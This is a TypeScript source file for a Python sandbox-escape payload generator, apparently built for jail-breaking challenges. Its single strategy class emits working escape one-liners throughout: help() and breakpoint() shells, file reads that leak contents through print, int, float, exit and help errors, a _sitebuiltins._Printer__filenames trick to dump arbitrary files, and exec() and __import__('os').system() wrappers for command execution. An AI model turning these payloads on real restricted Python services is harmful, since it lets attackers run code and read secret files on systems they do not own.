import type { LimitationState } from '../../../types';
import type { ChainResult } from '../types';
import type { SolverStrategy } from './types';
import { chainToResult } from './types';

/**
 * Direct RCE strategy — produces self-contained Python one-liners that
 * provide code execution or file reading directly, without needing to
 * chain through multiple gadgets.
 *
 * Payloads produced:
 * - help() — opens Python interactive help utility
 * - breakpoint() — opens pdb debugger
 * - print(*open(...)) — reads file via print (when code looks like a path)
 * - int(*open(...)) — reads file via ValueError exception leak to stderr
 * - help(*open(...)) — reads file via help display
 * - license() + _Printer__filenames — file read via license display
 */
export class DirectRCEStrategy implements SolverStrategy {
  name = 'DirectRCE';
  description = 'Self-contained Python one-liners for direct code execution and file reading';

  solve(code: string, _limitations: LimitationState): ChainResult[] {
    const results: ChainResult[] = [];

    // Always include entry-point payloads
    results.push(chainToResult({
      payload: 'help()',
      technique: 'Direct RCE: interactive help',
    }));

    results.push(chainToResult({
      payload: 'breakpoint()',
      technique: 'Direct RCE: pdb debugger',
    }));

    // Check if user code looks like a file path
    const isPath = code.startsWith('/') || code.startsWith('.');

    if (isPath) {
      // File-reading payloads using the user-provided path
      const escapedPath = code.replace(/'/g, "\\'");

      results.push(chainToResult({
        payload: `print(*open('${escapedPath}'))`,
        technique: `Direct RCE: print(*open(${escapedPath}))`,
      }));

      results.push(chainToResult({
        payload: `int(*open('${escapedPath}'))`,
        technique: `Direct RCE: int(*open(...)) exception leak`,
      }));

      results.push(chainToResult({
        payload: `help(*open('${escapedPath}'))`,
        technique: `Direct RCE: help(*open(...))`,
      }));

      results.push(chainToResult({
        payload: `exit(*open('${escapedPath}'))`,
        technique: `Direct RCE: exit(*open(...)) exit code leak`,
      }));

      results.push(chainToResult({
        payload: `float(*open('${escapedPath}'))`,
        technique: `Direct RCE: float(*open(...)) exception leak`,
      }));

      // license() + _Printer__filenames technique
      results.push(chainToResult({
        payload: `__import__('sys').modules['_sitebuiltins']._Printer__filenames=['${escapedPath}'];__import__('sys').modules['_sitebuiltins']._Printer('',__import__('sys').stdout).print_data()`,
        technique: 'Direct RCE: license() _Printer__filenames',
      }));
    } else {
      // Non-path code: produce generic code-execution wrappers
      // These wrap the user's intended code in direct execution patterns
      results.push(chainToResult({
        payload: `exec(${JSON.stringify(code)})`,
        technique: 'Direct RCE: exec(userCode)',
      }));

      // __import__('os').system() — import + execute in one step,
      // works even when exec is restricted
      results.push(chainToResult({
        payload: `__import__('os').system(${JSON.stringify(code)})`,
        technique: 'Direct RCE: __import__("os").system(userCode)',
      }));
    }

    return results;
  }
}
